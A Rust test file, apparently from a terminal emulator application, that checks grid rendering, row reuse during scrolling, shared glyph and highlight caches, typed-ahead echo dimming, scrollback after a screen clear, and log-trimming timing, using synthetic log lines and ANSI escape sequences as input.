        let mut took = Duration::ZERO;
        for _ in 0..frames {
            for _ in 0..3 {
                g.feed(line(i));
                i += 1;
            }
            if !cached {
                *g.cache.highlights.borrow_mut() = Default::default();
            }
            let Grid { term, font, origin, scale, palette, highlighter, focused, cursor_visible, cache, .. } = &mut g;
            let look = GridLook {
                font,
                origin: *origin,
                scale: *scale,
                palette,
                highlighter,
                focused: *focused,
                cursor_visible: *cursor_visible,
                current_match: &[],
                match_foreground: MATCH_TEXT,
                prediction: None,
                settle_cursor: None,
            };
            let start = Instant::now();
            layout_grid(term, &FakeShaper, &look, cache);
            took += start.elapsed();
        }
        eprintln!("{name}: {:?} per 160x45 frame scrolled by output", took / frames);
    }
}

#[test]
fn typing_ahead_of_its_echo_is_drawn_dimmed_with_the_cursor_after_it() {
    use super::predict::Overlay;
    let mut g = Grid::new(20, 3);
    g.feed("$ ls");
    g.frame("prompt");
    let row = |g: &Grid| (g.cache.rows[0].glyphs.len(), g.cache.rows[0].cursor_bars[0].0.origin.x);
    let (glyphs, cursor_x) = row(&g);
    let dimmed = |g: &Grid| g.cache.rows[0].glyphs.iter().filter(|glyph| glyph.color.a < 0.9).count();
    assert_eq!(dimmed(&g), 0);

    // " -l" typed after "ls", not echoed yet.
    g.prediction = Some(Overlay { line: Line(0), cells: vec![(4, ' '), (5, '-'), (6, 'l')], cursor: 7 });
    assert_eq!(g.frame("typed ahead"), 1, "only the typing's row");
    assert_eq!(row(&g).0, glyphs + 2);
    assert_eq!(dimmed(&g), 2);
    assert!((f32::from(row(&g).1 - cursor_x) - f32::from(g.font.cell_w) * 3.).abs() < 0.01, "the cursor is after the typing");

    // The echo of the first two: they show as the server drew them, the rest stays dimmed.
    g.feed(" -");
    g.prediction = Some(Overlay { line: Line(0), cells: vec![(6, 'l')], cursor: 7 });
    g.frame("partly echoed");
    assert_eq!(dimmed(&g), 1);
    g.feed("l");
    g.prediction = None;
    g.frame("echoed");
    assert_eq!(dimmed(&g), 0);
    assert_eq!(row(&g).0, glyphs + 2);
}

#[test]
fn scrolling_to_the_top_stops_above_what_a_clear_hid() {
    use crate::session::{EventProxy, GridSize, new_term};
    use alacritty_terminal::grid::{Dimensions as _, Scroll};
    use alacritty_terminal::index::{Column, Line};

    let (tx, _rx) = futures::channel::mpsc::unbounded();
    let term = new_term(GridSize { cols: 20, rows: 4, cell_width: 8, cell_height: 16 }, 100, EventProxy::new(tx));
    let mut term = term.lock();
    let mut parser: alacritty_terminal::vte::ansi::Processor = alacritty_terminal::vte::ansi::Processor::new();
    let rows = |from: usize, to: usize| (from..to).map(|i| format!("row {i}\r\n")).collect::<String>();
    parser.advance(&mut *term, rows(0, 10).as_bytes());
    parser.advance(&mut *term, b"\x1b[H\x1b[2J$ ");
    parser.advance(&mut *term, rows(10, 15).as_bytes());
    // What the rail's top arrow does (through `scroll_view`).
    term.scroll_display(Scroll::Top);
    let grid = term.grid();
    assert_eq!(grid.display_offset(), grid.history_size());
    let top = &grid[Line(-(grid.display_offset() as i32))];
    let text: String = (0..grid.columns()).map(|c| top[Column(c)].c).collect();
    assert_eq!(text.trim_end(), "$ row 10", "the oldest row shown is the first after the clear");
    assert_eq!(grid.hidden_history(), 10, "what the clear hid stays hidden until restored");
}

#[test]
fn shared_glyph_cache_reuses_shaped_glyphs_across_views() {
    let mut a = Grid::new(20, 3);
    let mut b = Grid::new(20, 3);
    // In the app, every TerminalView shares the global `ActiveHighlights` `Arc`.
    b.highlighter = a.highlighter.clone();
    a.cache = GridCache::with_shared_glyphs();
    b.cache = GridCache::with_shared_glyphs();
    assert!(std::rc::Rc::ptr_eq(&a.cache.glyphs, &b.cache.glyphs));
    assert!(std::rc::Rc::ptr_eq(&a.cache.highlights, &b.cache.highlights));
    a.feed("hello ERROR");
    assert_eq!(a.frame("first view"), 3);
    let cached = a.cache.glyphs.borrow().len();
    let scans_after_a = a.cache.highlights.borrow().scans;
    assert!(cached > 0);
    // Second view with identical content reuses the shared highlight cache without re-scanning.
    b.feed("hello ERROR");
    assert_eq!(b.frame("second view"), 3);
    assert_eq!(b.cache.highlights.borrow().scans, scans_after_a);
    // Releasing buffers on a hidden view keeps the shared caches warm for other views.
    a.cache.release_buffers();
    assert!(a.cache.rows.is_empty() && a.cache.rows.capacity() == 0);
    assert_eq!(b.cache.glyphs.borrow().len(), cached);
    // Next paint on the released view lays out every row again cleanly.
    assert_eq!(a.frame("shown again"), 3);
    assert_eq!(a.cache.rows.len(), 3);
}

#[cfg(target_os = "linux")]
#[test]
fn typing_clears_the_sign_in_error() {
    use super::{ActivePrompt, TerminalView, headless};
    use gpui::AppContext as _;
    headless::in_window(900., |window, cx| TerminalView::new("web01", 100, window, cx), |window, view, cx| {
        let (reply, _answer) = futures::channel::oneshot::channel();
        let error = Some("Wrong password.".to_string());
        let prompt = crate::session::Prompt::Input { label: "Password".into(), secret: true, remember: None, error, reply };
        let event = crate::session::SessionEvent::Prompt(prompt);
        cx.update_window(window, |_, window, cx| view.update(cx, |this, cx| this.on_session_event(event, window, cx))).unwrap();
        let shown = |cx: &gpui::App| match &view.read(cx).prompt {
            Some(ActivePrompt::Input { input, error, .. }) => (input.clone(), error.is_some()),
            _ => panic!("no question"),
        };
        let (input, wrong) = shown(cx);
        assert!(wrong);
        input.update(cx, |_, cx| cx.emit(gpui_component::input::InputEvent::Change));
        assert!(!shown(cx).1);
    });
}

#[test]
fn grid_reuses_rows_when_scrolling_output_and_scrollback() {
    let mut g = Grid::new(80, 12);
    for i in 0..40 {
        // Include box-drawing on every 7th row to verify `prims` are re-laid out at their new `y`.
        let extra = if i % 7 == 0 { " \u{2500}\u{2524}" } else { "" };
        g.feed(format!("line {i:02} INFO api GET /items/{i} 200ms{extra}\r\n"));
    }
    assert_eq!(g.frame("initial"), 12);

    // Output scrolls by 2 lines: only the 2 new lines + cursor/prims rows are laid out.
    g.feed("line 40 ERROR timeout\r\nline 41 WARN retry\r\n");
    let laid = g.frame("output scroll 2");
    assert!(laid <= 5, "expected shifted rows reused, laid out {laid}");

    // User scrolls up by 3 lines, then down by 3 lines into scrollback.
    g.term.lock().scroll_display(Scroll::Delta(3));
    let laid = g.frame("scroll up 3");
    assert!(laid <= 6, "expected shifted rows reused on scroll up, laid out {laid}");

    g.term.lock().scroll_display(Scroll::Delta(-3));
    let laid = g.frame("scroll down 3");
    assert!(laid <= 6, "expected shifted rows reused on scroll down, laid out {laid}");

    // OSC 11 background override invalidates cached rows and prevents trailing-blank trim.
    g.feed("\x1b]11;rgb:10/20/30\x07");
    assert_eq!(g.frame("osc 11 background"), 12);
    g.feed("\x1b]111\x07");
    assert_eq!(g.frame("osc 111 reset"), 12);

    // Background-fill highlight rules disable trailing-blank trim so full-line fills still work.
    let kw = crate::highlight::Keyword {
        text: "ERROR.*".into(),
        enabled: true,
        is_reg_exp: Some(true),
        is_case_sensitive: Some(false),
        foreground: None,
        foreground_color: None,
        background: Some(true),
        background_color: Some("#441111".into()),
        bold: None,
        is_match_group: None,
        match_group: None,
        extra: Default::default(),
    };
    g.highlighter = Arc::new(Highlighter::new(&[kw]));
    assert_eq!(g.frame("bg fill rule"), 12);
    g.feed("line 42 INFO ok\r\n");
    assert!(g.frame("scroll with bg fill rule") <= 5);
}

#[test]
#[ignore]
fn bench_grid_frames_while_user_scrolls() {
    let sets = crate::highlight::load(std::path::Path::new("/nonexistent/komando-grid-scroll-bench")).0;
    let rules = Arc::new(Highlighter::from_sets(&sets, &[]));
    let mut g = Grid::new(160, 45);
    g.highlighter = rules;
    for i in 0..500u64 {
        let level = ["\x1b[31mERROR", "\x1b[33mWARN ", "\x1b[32mINFO ", "\x1b[32mINFO "][(i % 4) as usize];
        g.feed(format!(
            "\x1b[2m2026-11-13 10:{:02}:{:02}.{:03}\x1b[0m {level}\x1b[0m api GET /api/items/{i} from 10.0.{}.{} 200 in {}ms healthy\r\n",
            i / 60 % 60,
            i % 60,
            i % 1000,
            i % 256,
            i * 7 % 256,
            i % 997,
        ));
    }
    let look_and_run = |g: &mut Grid| {
        let Grid { term, font, origin, scale, palette, highlighter, focused, cursor_visible, cache, .. } = g;
        let look = GridLook {
            font,
            origin: *origin,
            scale: *scale,
            palette,
            highlighter,
            focused: *focused,
            cursor_visible: *cursor_visible,
            current_match: &[],
            match_foreground: MATCH_TEXT,
            prediction: None,
            settle_cursor: None,
        };
        layout_grid(term, &FakeShaper, &look, cache);
    };
    look_and_run(&mut g);
    let frames = 400u32;
    let mut dir = 3i32;
    let mut took = Duration::ZERO;
    for f in 0..frames {
        if f % 100 == 99 {
            dir = -dir;
        }
        g.term.lock().scroll_display(Scroll::Delta(dir));
        let start = Instant::now();
        look_and_run(&mut g);
        took += start.elapsed();
    }
    eprintln!("user scroll (3 lines/frame, 160x45, default rules): {:?}/frame", took / frames);
}

/// Rules read a row as wide as the terminal, blanks to its end, whatever the grid copies of it.
#[test]
fn highlight_rules_see_the_same_row_with_the_cursor_or_a_selection_on_it() {
    let rule = |text: &str| crate::highlight::Keyword {
        text: text.into(),
        enabled: true,
        is_reg_exp: Some(true),
        is_case_sensitive: Some(true),
        foreground: Some(true),
        foreground_color: Some("#12ab34".into()),
        background: None,
        background_color: None,
        bold: None,
        is_match_group: None,
        match_group: None,
        extra: Default::default(),
    };
    // `$` is past the blanks of a short row, and a blank follows its last word.
    for (pattern, colored) in [("done$", false), (r"done\s", true), (r"done {12}$", true)] {
        let mut g = Grid::new(20, 4);
        let set = HighlightSet { id: "set".into(), name: "Set".into(), keywords: vec![rule(pattern)], extra: Default::default() };
        g.highlighter = Arc::new(Highlighter::from_sets(&[set], &[]));
        let color = |g: &mut Grid, what: &str| {
            g.frame(what);
            g.cache.rows[0].glyphs[4].color
        };
        g.feed("all done\r\n");
        let plain = rgb_to_hsla(g.palette.foreground);
        assert_eq!(color(&mut g, "output") != plain, colored, "{pattern}: output");
        let hit = super::highlighted_at(&*g.term.lock(), &g.highlighter, GridPoint::new(Line(0), Column(5)));
        assert_eq!(hit.is_some(), colored, "{pattern}: under the pointer");
        g.feed("\x1b[1;15H");
        assert_eq!(color(&mut g, "cursor") != plain, colored, "{pattern}: cursor past the text");
        g.feed("\x1b[3;1H");
        g.select(SelectionType::Block, (0, 15), (0, 17));
        assert_eq!(color(&mut g, "selection") != plain, colored, "{pattern}: selection past the text");
    }
}

/// A log that never pauses for long is trimmed all the same, and a pass that waited its time isn't
/// put off again.
#[test]
fn rows_are_trimmed_while_output_never_pauses() {
    use super::{TRIM_DELAY, TRIM_LATEST, TrimSchedule};
    let start = Instant::now();
    let ms = Duration::from_millis;
    let mut schedule = TrimSchedule::default();
    // Output every 100 ms: each puts the pass off, but never past the latest time.
    let mut due = start;
    let mut at = start;
    while let Some(delay) = schedule.output(at) {
        assert!(delay <= TRIM_DELAY);
        assert!(due == start || due > at, "the pass started and was stopped again");
        due = at + delay;
        at += ms(100);
        assert!(at <= start + TRIM_LATEST, "put off for good");
    }
    assert_eq!(due, start + TRIM_LATEST);
    assert_eq!(schedule.output(at + ms(700)), None, "still under way");
    // The next rows wait for a pause again.
    schedule.finished();
    assert_eq!(schedule.output(at + ms(800)), Some(TRIM_DELAY));
}
